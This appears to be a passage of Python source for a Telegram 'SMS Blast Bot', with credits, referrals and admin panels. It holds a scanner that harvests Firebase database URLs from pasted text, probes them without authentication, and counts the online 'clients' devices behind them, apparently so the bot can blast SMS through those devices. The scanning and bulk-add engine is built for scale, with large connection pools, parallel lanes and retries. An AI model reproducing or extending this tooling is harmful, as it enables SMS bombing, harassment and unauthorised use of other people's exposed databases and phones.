        d["users"][k] = {
            "name": name, "uses": 0, "credits": 0,
            "joined_at": int(time.time()),
            "refer_code": None, "referred_by": None,
            "sms_history": []
        }
        return True
    return False

def log_activity(d: dict, action: str, uid: int, details: str = ""):
    d.setdefault("activity_log", []).append({
        "timestamp": int(time.time()), "uid": uid, "action": action, "details": details
    })
    if len(d["activity_log"]) > 1000:
        d["activity_log"] = d["activity_log"][-1000:]

def is_main_owner(uid: int) -> bool:
    return uid == MAIN_OWNER

def is_owner(uid: int, d: dict) -> bool:
    return uid in d.get("owners", [MAIN_OWNER]) or uid in SUPER_ADMINS

def is_admin(uid: int, d: dict) -> bool:
    return is_owner(uid, d) or uid in d.get("admins", [])

def is_banned(uid: int, d: dict) -> bool:
    return uid in d.get("banned", [])

def can_use(uid: int, d: dict) -> bool:
    if is_banned(uid, d):
        return False
    if is_admin(uid, d):
        return True
    if d.get("free_mode"):
        return True
    if uid in d.get("approved", []):
        return True
    return False

def role_tag(uid: int, d: dict) -> str:
    if is_main_owner(uid): return f"{em(EMOJI_CROWN, '👑')} ᴍᴀɪɴ ᴏᴡɴᴇʀ"
    if is_owner(uid, d): return f"{em(EMOJI_CROWN, '🔱')} ᴏᴡɴᴇʀ"
    if uid in d.get("admins", []): return f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴ"
    if uid in d.get("approved", []): return f"{em(EMOJI_CHECK, '✅')} ᴀᴘᴘʀᴏᴠᴇᴅ"
    if d.get("free_mode"): return f"{em(EMOJI_GIFT, '🆓')} ғʀᴇᴇ ᴜsᴇʀ"
    return f"{em(EMOJI_CROSS, '❌')} ɴᴏ ᴀᴄᴄᴇss"

def get_user_credits(uid: int, d: dict) -> int:
    return d.get("users", {}).get(str(uid), {}).get("credits", 0)

def add_credits(uid: int, amount: int, d: dict):
    k = str(uid)
    if k not in d.get("users", {}):
        d["users"][k] = {"credits": 0}
    d["users"][k]["credits"] = d["users"][k].get("credits", 0) + amount

def deduct_credits(uid: int, amount: int, d: dict) -> bool:
    k = str(uid)
    if k in d.get("users", {}):
        current = d["users"][k].get("credits", 0)
        if current >= amount:
            d["users"][k]["credits"] = current - amount
            return True
    return False

def generate_user_refer_code(uid: int, d: dict) -> str:
    k = str(uid)
    if k in d.get("users", {}) and d["users"][k].get("refer_code"):
        return d["users"][k]["refer_code"]
    while True:
        code = "REF" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
        exists = any(u.get("refer_code") == code for u in d.get("users", {}).values())
        if not exists:
            break
    if k in d.get("users", {}):
        d["users"][k]["refer_code"] = code
    return code

def process_referral(new_uid: int, code: str, d: dict) -> tuple:
    referrer_uid = None
    for uid_str, udata in d.get("users", {}).items():
        if udata.get("refer_code") == code:
            referrer_uid = int(uid_str)
            break
    if not referrer_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ɪɴᴠᴀʟɪᴅ ʀᴇғᴇʀʀᴀʟ ᴄᴏᴅᴇ!", None
    if referrer_uid == new_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴘɴᴀ ᴄᴏᴅᴇ ᴋʜᴜᴅ ᴜsᴇ ɴᴀʜɪɴ ᴋᴀʀ sᴀᴋᴛᴇ!", None
    if d["users"].get(str(new_uid), {}).get("referred_by"):
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴀᴘ ᴘᴇʜʟᴇ sᴇ ʀᴇғᴇʀ ʜᴏ ᴄʜᴜᴋᴇ ʜᴀɪɴ!", None
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    add_credits(new_uid, ref_credits, d)
    add_credits(referrer_uid, ref_credits, d)
    d["users"][str(new_uid)]["referred_by"] = referrer_uid
    save(d)
    return True, f"{em(EMOJI_GIFT, '🎉')} ᴡᴇʟᴄᴏᴍE! ᴀᴀᴘᴋᴏ {ref_credits} ᴄʀᴇᴅɪᴛs ᴍɪʟᴇ ʜᴀɪɴ!", referrer_uid

async def send_welcome(bot: Bot, chat_id: int, d: dict, extra: str = ""):
    """Media-aware, custom-text-aware welcome message. Falls back to random video + default caption."""
    wel = d.get("welcome", {})
    if not wel.get("enabled", True):
        return
    default_caption = f"{em(EMOJI_ROCKET, '🚀')} Welcome to SMS Blast Bot!\nOwner: {SUPER_ADMIN_NAME}{extra}"
    custom_text = wel.get("text")
    caption = custom_text if custom_text else default_caption
    media = wel.get("media")
    media_type = wel.get("media_type")
    if media:
        try:
            if media_type == "video":
                await bot.send_video(chat_id, media, caption=caption, parse_mode="HTML")
            elif media_type == "animation":
                await bot.send_animation(chat_id, media, caption=caption, parse_mode="HTML")
            else:
                await bot.send_photo(chat_id, media, caption=caption, parse_mode="HTML")
            return
        except Exception as e:
            log.warning(f"Welcome media send failed, falling back: {e}")
    if custom_text:
        try:
            await bot.send_message(chat_id, custom_text, parse_mode="HTML")
            return
        except Exception as e:
            log.warning(f"Welcome text send failed, falling back to video: {e}")
    await send_random_video(bot, chat_id, caption=default_caption)

async def send_random_video(bot: Bot, chat_id: int, caption: str = ""):
    d = load()
    videos = d.get("videos", [])
    if videos:
        video_item = random.choice(videos)
        try:
            await bot.send_video(chat_id, video=video_item, caption=caption, parse_mode="HTML")
        except Exception as e:
            log.error(f"Failed to send random video: {e}")

def kb(*rows) -> InlineKeyboardMarkup:
    # Rule: ALL inline buttons use font_bold_smallcaps — safe even if caller
    # already ran sc() on the label (those glyphs aren't plain A-Z/a-z, so
    # font_bold_smallcaps just leaves them as-is, no double-mangling).
    # NEW: har button ko balanced 3-colour style bhi milta hai (blue dominant nahi).
    color_rows = balance_rows([[{"label": t, "data": c} for t, c in row] for row in rows])
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            cbtn(font_bold_smallcaps(t), c, color=color_rows[i][j])
            for j, (t, c) in enumerate(row)
        ]
        for i, row in enumerate(rows)
    ])

def speed_kb(prefix: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            btn("ғᴀsᴛ", f"{prefix}:speed:fast", EMOJI_ROCKET, "🚀"),
            btn("ᴍᴇᴅɪᴜᴍ", f"{prefix}:speed:medium", EMOJI_STAR, "⚡"),
            btn("sʟᴏᴡ", f"{prefix}:speed:slow", EMOJI_PHONE, "🐢")
        ],
        [btn("ᴄᴀɴᴄᴇʟ", f"{prefix}:home", EMOJI_CROSS, "❌")]
    ])

def progress_bar(current: int, total: int, width: int = 20) -> str:
    if total <= 0:
        return "░" * width
    filled = min(width, int(width * current / total))
    return "█" * filled + "░" * (width - filled)

def progress_text(sent: int, failed: int, total: int, credits: int = None, speed_label: str = "⚡ MEDIUM") -> str:
    bar = progress_bar(sent + failed, total)
    percent = int(((sent + failed) / total) * 100) if total > 0 else 0
    lines = [
        f"{em(EMOJI_WARNING, '⏳')} <b>{sc('sending sms...')}</b>\n",
        f"{bar} <b>{percent}%</b>\n",
        f"{em(EMOJI_CHECK, '✅')} sᴇɴᴛ: <b>{sent}</b>",
        f"{em(EMOJI_CROSS, '❌')} ғᴀɪʟᴇᴅ: <b>{failed}</b>",
        f"{em(EMOJI_STAR, '📊')} ᴘʀᴏɢʀᴇss: <b>{sent + failed}</b> / <b>{total}</b>",
        f"{em(EMOJI_ROCKET, '⚡')} sᴘᴇᴇᴅ: <b>{speed_label}</b>\n",
    ]
    if credits is not None:
        lines.append(f"{em(EMOJI_MONEY, '💳')} ᴄʀᴇᴅɪᴛs ʟᴇғᴛ: <b>{credits}</b>")
    lines.append(f"\n<i>{em(EMOJI_WARNING, '🛑')} sᴛᴏᴘ ʙᴜᴛᴛᴏɴ ᴅᴀʙᴀʏᴇɪɴ ᴀɢᴀʀ ʙᴇᴇᴄʜ ᴍᴇɪɴ ʀᴏᴋɴᴀ ʜᴏ.</i>")
    return "\n".join(lines)

def stop_send_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("sᴛᴏᴘ sᴇɴᴅɪɴɢ", "user:stop_send", EMOJI_CROSS, "🛑")]
    ])

def mask_number(number: str) -> str:
    if len(number) <= 4:
        return number
    return number[:2] + "******" + number[-4:]

def get_scan_status() -> str:
    global SCAN_STATUS, CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS

    if SCANNING_IN_PROGRESS:
        return f"{em(EMOJI_WARNING, '⏳')} sᴄᴀɴɴɪɴɢ..."

    if not CACHED_DEVICES:
        return f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs"

    device_count = len(CACHED_DEVICES)
    time_diff = time.time() - LAST_SCAN_TIME

    if time_diff < 60:
        return f"{em(EMOJI_CHECK, '🟢')} {device_count} ᴅᴇᴠɪᴄᴇs"
    elif time_diff < 300:
        return f"{em(EMOJI_WARNING, '🟡')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"
    else:
        return f"{em(EMOJI_CROSS, '🔴')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"

async def background_firebase_scanner(bot: Bot):
    global CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS, SCAN_STATUS, DEVICE_HEALTH_LOG

    log.info("Background Firebase Scanner STARTED")
    first_scan_done = False

    while True:
        # NOTE (SPEED FIX): bulk add (TXT / clipboard / 200-ok) chal raha ho to
        # scanner apna scan rok kar baith jaata hai — warna dono ek saath
        # network use karte hain aur bulk add slow lagta hai.
        if bulk_add_running():
            SCAN_STATUS = f"{em(EMOJI_WARNING, '⏸')} ᴘᴀᴜsᴇᴅ (ʙᴜʟᴋ ᴀᴅᴅ ʀᴜɴɴɪɴɢ)"
            # Bulk add khatam hone ka intezaar (max 30s chunk mein, taaki
            # shutdown/restart ke waqt loop responsive rahe).
            await wait_for_bulk_idle(max_wait=30.0)
            continue

        async with SCAN_LOCK:
            if SCANNING_IN_PROGRESS:
                await asyncio.sleep(5)
                continue
            SCANNING_IN_PROGRESS = True

        SCAN_STATUS = f"{em(EMOJI_WARNING, '🔍')} sᴄᴀɴɴɪɴɢ ғɪʀᴇʙᴀsᴇ ᴀᴘɪs..."
        start_scan = time.time()

        try:
            d = load()
            fbs = d.get("firebases", [])

            if not fbs:
                SCAN_STATUS = f"{em(EMOJI_WARNING, '⚠️')} ɴᴏ ғɪʀᴇʙᴀsᴇ ᴅʙs ᴄᴏɴғɪɢᴜʀᴇᴅ"
                CACHED_DEVICES = []
                async with SCAN_LOCK:
                    SCANNING_IN_PROGRESS = False
                await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)
                continue

            devices = await get_all_online_devices(d)
            scan_duration = time.time() - start_scan

            CACHED_DEVICES = devices

            for fb in fbs:
                fb_id = fb["id"]
                fb_label = fb.get("label", fb["url"][:30])
                fb_online = sum(1 for dv in devices if dv["fb_id"] == fb_id)
                FB_DEVICE_COUNTS[fb_id] = {
                    "label": fb_label,
                    "online": fb_online,
                    "last_update": int(time.time())
                }
            LAST_SCAN_TIME = time.time()

            # Cache a full, always-fresh per-firebase report (regenerated every
            # scan cycle, ~1 min) so "Download Report" serves instantly instead
            # of re-scanning on click.
            global CACHED_FULL_REPORT
            _report_lines = [f"=== FULL FIREBASE REPORT (as of {fmt_time(int(time.time()))}) ===", ""]
            for fb in fbs:
                fb_id = fb["id"]
                fb_online = sum(1 for dv in devices if dv["fb_id"] == fb_id)
                _report_lines.append(
                    f"{fb.get('label', fb['url'])} | {fb['url']} | online={fb_online} | total={fb.get('total', 0)}"
                )
            _report_lines.append("")
            _report_lines.append(f"TOTAL: {len(fbs)} firebases, {len(devices)} devices online")
            CACHED_FULL_REPORT = "\n".join(_report_lines)

            health_entry = {
                "timestamp": int(time.time()),
                "devices_found": len(devices),
                "dbs_scanned": len(fbs),
                "duration_sec": round(scan_duration, 2),
                "status": "healthy" if devices else "no_devices"
            }
            DEVICE_HEALTH_LOG.append(health_entry)
            if len(DEVICE_HEALTH_LOG) > 100:
                DEVICE_HEALTH_LOG = DEVICE_HEALTH_LOG[-100:]

            if devices:
                SCAN_STATUS = f"{em(EMOJI_CHECK, '🟢')} {len(devices)} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"
                log.info(f"[BG-SCAN] {len(devices)} devices online | {len(fbs)} DBs | {scan_duration:.1f}s")

                current_fb_ids = {fb["id"] for fb in fbs}
                stale_fb_ids = [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]
                for stale in stale_fb_ids:
                    FB_DEVICE_COUNTS.pop(stale, None)

                if not first_scan_done:
                    try:
                        await bot.send_message(
                            MAIN_OWNER,
                            f"{em(EMOJI_ROCKET, '🚀')} <b>{sc('background scanner active!')}</b>\n\n"
                            f"{em(EMOJI_PHONE, '📱')} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ: <b>{len(devices)}</b>\n"
                            f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs: <b>{len(fbs)}</b>\n"
                            f"{em(EMOJI_GEAR, '🔄')} ᴀᴜᴛᴏ-sᴄᴀɴ: ᴇᴠᴇʀʏ <b>1 ᴍɪɴᴜᴛᴇ</b>\n"
                            f"{em(EMOJI_WARNING, '⏱')} sᴄᴀɴ ᴛɪᴍᴇ: <b>{scan_duration:.1f}s</b>\n\n"
                            f"<i>{sc('bot is now running in ultra mode with per-user sessions.')}</i>",
                            parse_mode="HTML"
                        )
                    except Exception as e:
                        log.warning(f"Owner notify failed: {e}")
                    first_scan_done = True
            else:
                SCAN_STATUS = f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"

        except Exception as e:
            SCAN_STATUS = f"{em(EMOJI_CROSS, '❌')} ᴇʀʀᴏʀ: {str(e)[:30]}"
            log.error(f"[BG-SCAN] Error: {e}")
        finally:
            async with SCAN_LOCK:
                SCANNING_IN_PROGRESS = False

        # AUTO-REFRESH: every owner/admin who has their panel open gets it
        # silently updated in place (edit_text) each scan cycle — no Refresh
        # or /start needed. A message that fails to edit (too old, deleted,
        # or chat closed) is just dropped from the list, nothing else breaks.
        try:
            d2 = load()
            dead = []
            for uid, msg_id in list(LIVE_PANEL_MESSAGES.items()):
                try:
                    if is_owner(uid, d2):
                        panel_text = owner_panel_text(d2)
                        panel_kb = owner_kb(d2)
                    elif is_admin(uid, d2):
                        panel_text = admin_panel_text(d2)
                        panel_kb = admin_kb(d2)
                    else:
                        dead.append(uid)
                        continue
                    await bot.edit_message_text(panel_text, chat_id=uid, message_id=msg_id,
                                                 reply_markup=panel_kb, parse_mode="HTML")
                except TelegramBadRequest as e:
                    if "message is not modified" not in str(e).lower():
                        dead.append(uid)
                except Exception as e:
                    log.warning(f"auto-refresh panel for {uid} failed: {e}")
                    dead.append(uid)
            for uid in dead:
                LIVE_PANEL_MESSAGES.pop(uid, None)
        except Exception as e:
            log.warning(f"auto-refresh loop error: {e}")

        await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)

def schedule_auto_delete(bot: Bot, chat_id: int, message_id: int, delay: float = 10.0):
    """Deletes a non-essential message (ping replies, status pings) after
    `delay` seconds. Fire-and-forget; never used on a message that's actively
    part of an in-progress job, so running work is never touched."""
    async def _runner():
        try:
            await asyncio.sleep(delay)
            await bot.delete_message(chat_id, message_id)
        except Exception:
            pass
    asyncio.create_task(_runner())

def get_cached_devices() -> list:
    return CACHED_DEVICES

# ================================================================
# ⚡ SHARED HTTP SESSION (SPEED FIX)
#    PEHLE: har single request ke liye naya `aiohttp.ClientSession()`
#    banta tha — 400+ URLs check karne par hazaaron naye TCP/TLS
#    handshakes = bahut slow + sockets exhaust. AB: POORI app ke liye
#    EK hi connection pool wala session (keep-alive + DNS cache), isliye
#    requests 5-10x fast ho jaati hain.
# ================================================================
_HTTP_SESSION = None
_HTTP_SESSION_LOCK = asyncio.Lock()

async def get_http_session() -> aiohttp.ClientSession:
    """App-wide shared aiohttp session (created lazily, auto-recreated if closed)."""
    global _HTTP_SESSION
    if _HTTP_SESSION is not None and not _HTTP_SESSION.closed:
        return _HTTP_SESSION
    async with _HTTP_SESSION_LOCK:
        if _HTTP_SESSION is None or _HTTP_SESSION.closed:
            connector = aiohttp.TCPConnector(
                limit=600,               # total parallel connections (bulk lanes ke liye)
                limit_per_host=60,
                ttl_dns_cache=600,
                enable_cleanup_closed=True,
            )
            _HTTP_SESSION = aiohttp.ClientSession(
                connector=connector,
                timeout=aiohttp.ClientTimeout(total=20)
            )
            log.info("Shared HTTP session created (pool=600)")
    return _HTTP_SESSION

BULK_ADD_LEASE_UNTIL = 0.0   # safety: flag kabhi permanently stuck na rahe

def bulk_add_begin(lease_sec: float = 1800.0):
    """Bulk add shuru — background scanner ko signal do ki wo pause ho."""
    global BULK_ADD_ACTIVE, BULK_ADD_LEASE_UNTIL
    BULK_ADD_ACTIVE += 1
    BULK_ADD_LEASE_UNTIL = time.time() + lease_sec
    BULK_ADD_IDLE_FLAG.clear()

def bulk_add_end():
    """Bulk add khatam — scanner wapas normal chal sakta hai."""
    global BULK_ADD_ACTIVE, BULK_ADD_LEASE_UNTIL
    BULK_ADD_ACTIVE = max(0, BULK_ADD_ACTIVE - 1)
    if BULK_ADD_ACTIVE == 0:
        BULK_ADD_LEASE_UNTIL = 0.0
        BULK_ADD_IDLE_FLAG.set()

def bulk_add_running() -> bool:
    """True sirf tab jab bulk job sach mein chal raha ho (lease valid ho)."""
    return BULK_ADD_ACTIVE > 0 and time.time() < BULK_ADD_LEASE_UNTIL

async def wait_for_bulk_idle(max_wait: float = 0.0):
    """Scanner ke liye: agar bulk add chal raha hai to uska intezaar karo."""
    if not bulk_add_running():
        return
    try:
        await asyncio.wait_for(BULK_ADD_IDLE_FLAG.wait(), timeout=max_wait or None)
    except asyncio.TimeoutError:
        pass
    except asyncio.CancelledError:
        raise

async def close_http_session():
    global _HTTP_SESSION
    if _HTTP_SESSION is not None and not _HTTP_SESSION.closed:
        try:
            await _HTTP_SESSION.close()
        except Exception:
            pass
    _HTTP_SESSION = None

async def fb_get(base_url: str, path: str) -> dict:
    url = base_url.rstrip("/") + path
    try:
        s = await get_http_session()
        async with s.get(url, timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status == 200:
                txt = (await r.text()).strip()
                if txt == "null" or not txt:
                    return {}
                return json.loads(txt)
    except Exception as e:
        log.warning(f"fb_get {url}: {e}")
    return {}

async def fb_put(base_url: str, path: str, payload: dict) -> bool:
    url = base_url.rstrip("/") + path
    for attempt in range(3):
        try:
            s = await get_http_session()
            async with s.put(url, json=payload, timeout=aiohttp.ClientTimeout(total=6)) as r:
                if 200 <= r.status < 300:
                    return True
        except Exception as e:
            log.warning(f"fb_put attempt {attempt+1}: {e}")
        await asyncio.sleep(0.5 * (attempt + 1))
    return False

def device_is_online(device_data: dict) -> bool:
    return any([
        device_data.get("isOnline"),
        device_data.get("online"),
        device_data.get("connected"),
        device_data.get("status") in ("online", "active", True, 1)
    ])

# ================================================================
# 🔥 SMART FIREBASE VALIDATION + PARALLEL BULK-ADD ENGINE
#    - Checks EVERY candidate URL in parallel (not one-by-one) so a batch
#      of 20-100+ URLs finishes fast instead of crawling through them.
#    - Each URL gets up to 3 retries before being called "failed".
#    - Supports both *.firebaseio.com AND the newer region-based
#      *-default-rtdb.<region>.firebasedatabase.app domains.
#    - After the main pass, failed URLs get ONE more retry round (some
#      firebases are just slow/flaky, not actually dead) before the
#      final report is written.
# ================================================================
FIREBASE_URL_PATTERN = re.compile(
    r'(?:https?%3A%2F%2F|https?://)?([a-zA-Z0-9][a-zA-Z0-9\-]{1,62}\.firebaseio\.com)',
    re.IGNORECASE
)
FIREBASE_URL_PATTERN_V2 = re.compile(
    r'(?:https?%3A%2F%2F|https?://)?([a-zA-Z0-9][a-zA-Z0-9\-]{1,62}\.[a-zA-Z0-9\-]{2,40}\.firebasedatabase\.app)',
    re.IGNORECASE
)
# Kuch exports mein host aise likha hota hai: "myapp.firebaseio.com/" ya
# JSON ke andar \"myapp.firebaseio.com\" — dono upar ke patterns pakad lete hain.

def _smart_normalize(text: str) -> str:
    """SMART DETECTOR ka pehla step: text ko saaf karta hai taaki URL chhoote
    na. HTML entities (&amp; &#47;), URL-encoding (%2F %3A), zero-width
    characters aur invisible junk hataata hai."""
    if not text:
        return ""
    out = text
    try:
        out = html.unescape(out)
    except Exception:
        pass
    if "%" in out:
        try:
            from urllib.parse import unquote
            out = unquote(out)
        except Exception:
            pass
    # zero-width / BOM + non-breaking space
    for junk in ("\u200b", "\u200c", "\u200d", "\ufeff", "\u00a0"):
        out = out.replace(junk, " ")
    return out

def extract_firebase_urls(text: str) -> list:
    """SUPER SMART URL DETECTOR — kisi bhi text se saare Firebase URLs
    nikaalta hai (plain, JSON, HTML-escaped, URL-encoded, label ke saath).
    Dono formats support: *.firebaseio.com AND
    *-default-rtdb.<region>.firebasedatabase.app"""
    if not text:
        return []
    clean = _smart_normalize(text)
    found, seen = [], set()
    for pattern in (FIREBASE_URL_PATTERN, FIREBASE_URL_PATTERN_V2):
        for match in pattern.finditer(clean):
            host = match.group(1).lower().strip().strip(".")
            if not host or ".." in host:
                continue
            url = f"https://{host}"
            if url in seen:
                continue
            seen.add(url)
            found.append(url)
    return found

def extract_labeled_urls(text: str) -> list:
    """Label | URL format bhi support karta hai. Smart normalization ke baad
    kaam karta hai, isliye JSON/HTML/extra-text wala input bhi chalega."""
    results = []
    if not text:
        return results
    clean = _smart_normalize(text)
    for line in clean.splitlines():
        line = line.strip()
        if not line:
            continue
        urls = extract_firebase_urls(line)
        if not urls:
            continue
        label = None
        if "|" in line:
            parts = line.split("|", 1)
            candidate = parts[0].strip().strip('"\'`,;:[]{}')
            if candidate and not (FIREBASE_URL_PATTERN.search(candidate)
                                  or FIREBASE_URL_PATTERN_V2.search(candidate)):
                label = candidate[:30]
        for url in urls:
            results.append((label, url))
    if not results:
        for url in extract_firebase_urls(clean):
            results.append((None, url))
    return results

async def fb_get_json(base_url: str, path: str = ".json", timeout: float = 12) -> tuple:
    """Returns (status_code, data_or_None). Shared keep-alive session use karta
    hai (naya session per request NAHI) — isliye bulk check bahut fast hai."""
    url = base_url.rstrip("/") + path
    try:
        s = await get_http_session()
        async with s.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            if r.status == 200:
                txt = (await r.text()).strip()
                if txt == "null" or not txt:
                    return r.status, {}
                try:
                    return r.status, json.loads(txt)
                except Exception:
                    return r.status, None
            return r.status, None
    except Exception as e:
        log.warning(f"fb_get_json {url}: {e}")
        return 0, None

async def fb_check_single_url(url: str, timeout: float = 14) -> dict:
    """Checks one URL's status code + total nodes/devices + online count.

    NOTE (SPEED FIX — 99% STUCK BUG): pehle ye function har DB key ke liye aur
    HAR DEVICE ke liye alag request karta tha (1 + keys + devices requests,
    sab SEQUENTIAL). Ek firebase mein 500 devices ho to wo akela URL hi
    500+ requests leta tha — yahi wajah thi ki scan 455/456 par 99% pe atka
    rehta tha. Ab MAX 3 requests: root (shallow) + clients (shallow) +
    clients (full, ek hi baar) — online/offline memory mein count hote hain.
    """
    result = {"url": url, "status": 0, "valid": False, "total": 0, "online": 0, "db_overview": {}}
    status, root = await fb_get_json(url, "/.json?shallow=true", timeout=timeout)
    result["status"] = status
    if status != 200 or root is None or not isinstance(root, dict):
        return result

    keys = list(root.keys())
    if not keys:
        return result
    result["valid"] = True
    result["db_overview"] = {k: 0 for k in keys}

    st, clients_shallow = await fb_get_json(url, "/clients.json?shallow=true", timeout=timeout)
    if st == 200 and isinstance(clients_shallow, dict):
        result["db_overview"]["clients"] = len(clients_shallow)
        result["total"] = len(clients_shallow)

    if result["total"] > 0:
        # ONE full fetch — online/offline in-memory, koi per-device request nahi
        st2, clients_full = await fb_get_json(url, "/clients.json", timeout=timeout + 8)
        if st2 == 200 and isinstance(clients_full, dict):
            result["total"] = len(clients_full)
            online = 0
            for _dev_id, dev_data in clients_full.items():
                if isinstance(dev_data, dict) and device_is_online(dev_data):
                    online += 1
            result["online"] = online

    if not result["total"]:
        # clients node nahi hai — baaki nodes ka node-count overview (sirf
        # tab jab clients available na ho, warna ye extra requests waste hain)
        for key in keys[:6]:
            if key == "clients":
                continue
            try:
                stk, val = await fb_get_json(url, f"/{key}.json?shallow=true", timeout=timeout)
                if stk == 200 and isinstance(val, (dict, list)):
                    result["db_overview"][key] = len(val)
                    result["total"] += len(val)
            except Exception:
                pass
    return result

async def fb_check_with_retry(url: str, max_retries: int = 3, timeout: float = None) -> dict:
    """3 baar check karta hai. Agar kisi bhi baar valid+online>0 mile to pass."""
    timeout = timeout or _ADD_REQ_TIMEOUT
    history = []
    final = None
    for attempt in range(1, max_retries + 1):
        r = await fb_check_single_url(url, timeout=timeout)
        history.append({"attempt": attempt, "status": r["status"], "total": r["total"],
                         "online": r["online"], "valid": r["valid"]})
        if r["valid"] and r["total"] > 0 and r["online"] > 0:
            final = r; final["history"] = history; final["passed_on"] = attempt
            return final
        final = r
        # 200 mila aur root readable hai (valid=True) → DB jawab de raha hai.
        # Chahe online 0 ho ya clients node hi na ho, dobara poora scan karna
        # sirf time waste hai — pehle yahi retry har slow URL ko 2-3x scan
        # karaata tha, jisse batch ka aakhira hissa 99% par ruka lagta tha.
        if r["status"] == 200 and r["valid"]:
            break
        await asyncio.sleep(0.4 * attempt)
    if final is None:
        final = {"url": url, "valid": False, "status": 0, "total": 0, "online": 0, "db_overview": {}}
    final["history"] = history
    final["passed_on"] = None
    return final

async def fb_check_status_200(url: str, timeout: float = None) -> dict:
    """ADD-200-OK MODE: sirf HTTP 200 dekhta hai. Device 0 ho ya saare
    offline hon — 200 mile to valid. Device counts bhi saath laata hai
    (report ke liye), lekin decision sirf status code par hota hai."""
    timeout = timeout or _ADD_REQ_TIMEOUT
    result = {"url": url, "status": 0, "ok": False, "total": 0, "online": 0, "keys": 0}
    status, root = await fb_get_json(url, "/.json?shallow=true", timeout=timeout)
    result["status"] = status
    # NOTE: yahan DECISION sirf status par hai. 200 = add. Database khaali
    # (null / {}) ho, ya root dict ke bajaye kuch aur ho — koi farq nahi.
    if status != 200:
        return result
    result["ok"] = True
    if not isinstance(root, dict):
        return result
    result["keys"] = len(root)
    st, clients_shallow = await fb_get_json(url, "/clients.json?shallow=true", timeout=timeout)
    if st == 200 and isinstance(clients_shallow, dict):
        result["total"] = len(clients_shallow)
        if result["total"] and result["total"] <= 3000:
            st2, clients_full = await fb_get_json(url, "/clients.json", timeout=timeout + 8)
            if st2 == 200 and isinstance(clients_full, dict):
                result["total"] = len(clients_full)
                result["online"] = sum(
                    1 for v in clients_full.values()
                    if isinstance(v, dict) and device_is_online(v)
                )
    return result

async def fb_check_200_with_retry(url: str, max_retries: int = 2, timeout: float = None) -> dict:
    """200-OK mode ke liye soft retry: sirf tab dobara try karo jab request
    hi fail hui ho (timeout/connection). 200 na mile to retry waste hai."""
    final = None
    for attempt in range(1, max_retries + 1):
        r = await fb_check_status_200(url, timeout=timeout)
        r["attempt"] = attempt
        final = r
        if r["ok"]:
            return r
        if r["status"] not in (0, 429, 500, 502, 503, 504):
            return r          # real answer mil gaya (401/403/404) — retry bekar
        await asyncio.sleep(0.4 * attempt)
    return final


async def smart_add_firebases(text: str, d: dict, uid: int, progress_cb=None,
                              max_parallel: int = None, mode: str = "online",
                              lanes: int = None) -> dict:
    """Public entry point. Bulk job ke dauraan background scanner pause rehta
    hai aur (exception aane par bhi) finally mein wapas chalu ho jaata hai."""
    bulk_add_begin()
    try:
        return await _smart_add_firebases_impl(text, d, uid, progress_cb=progress_cb,
                                               max_parallel=max_parallel, mode=mode,
                                               lanes=lanes)
    finally:
        bulk_add_end()

async def _smart_add_firebases_impl(text: str, d: dict, uid: int, progress_cb=None,
                                    max_parallel: int = None, mode: str = "online",
                                    lanes: int = None) -> dict:
    """
    Text se URLs extract karta hai aur PARALLEL LANES mein check karta hai.

    mode="online"  -> valid + total>0 + online>0 hone par hi add (purana flow)
    mode="200"     -> sirf HTTP 200 mile to add (device 0 / sab offline bhi add)

    SAB URLs `lanes` (default 5) barsabar hisson mein divide hote hain aur har
    lane apni parallel limit ke saath chalti hai — chat mein LIVE message
    EK hi rehta hai (per-lane progress bhi usi message mein dikhta hai).

    NOTE (99% STUCK BUG FIX): pehle aakhri URL ek device-by-device sequential
    scan karta tha jismein 500+ requests lag sakti thi — isliye progress
    455/456 (99%) par minute+ ruka rehta tha. Ab (1) har URL max 3 requests
    leta hai, (2) har URL par hard timeout (_ADD_URL_TIMEOUT) hai, (3) progress
    Telegram edit hamesha lock ke BAAHAR hota hai, (4) aakhir mein 100% force
    hota hai. Progress kabhi 99% par nahi atkega.
    """
    candidates = extract_labeled_urls(text)
    if not candidates:
        return {"added": [], "skipped": [], "failed": [], "total_found": 0, "recovered": 0,
                "mode": mode}

    existing_urls = {fb["url"].rstrip("/").lower() for fb in d.get("firebases", [])}
    added, skipped, failed = [], [], []
    to_check, seen_in_batch = [], set()

    for label, url in candidates:
        url_norm = url.rstrip("/").lower()
        if url_norm in existing_urls or url_norm in seen_in_batch:
            skipped.append({"url": url, "reason": "duplicate"})
            continue
        seen_in_batch.add(url_norm)
        to_check.append((label, url))

    total = len(to_check)
    if not total:
        return {"added": [], "skipped": skipped, "failed": [], "total_found": len(candidates),
                "recovered": 0, "mode": mode}

    # ---------- LANE SPLIT: 532 URLs -> 5 lanes (round-robin, balanced) ----
    n_lanes = max(1, min(lanes or _ADD_LANE_COUNT, total))
    lane_jobs = [[] for _ in range(n_lanes)]
    for i, item in enumerate(to_check):
        lane_jobs[i % n_lanes].append(item)

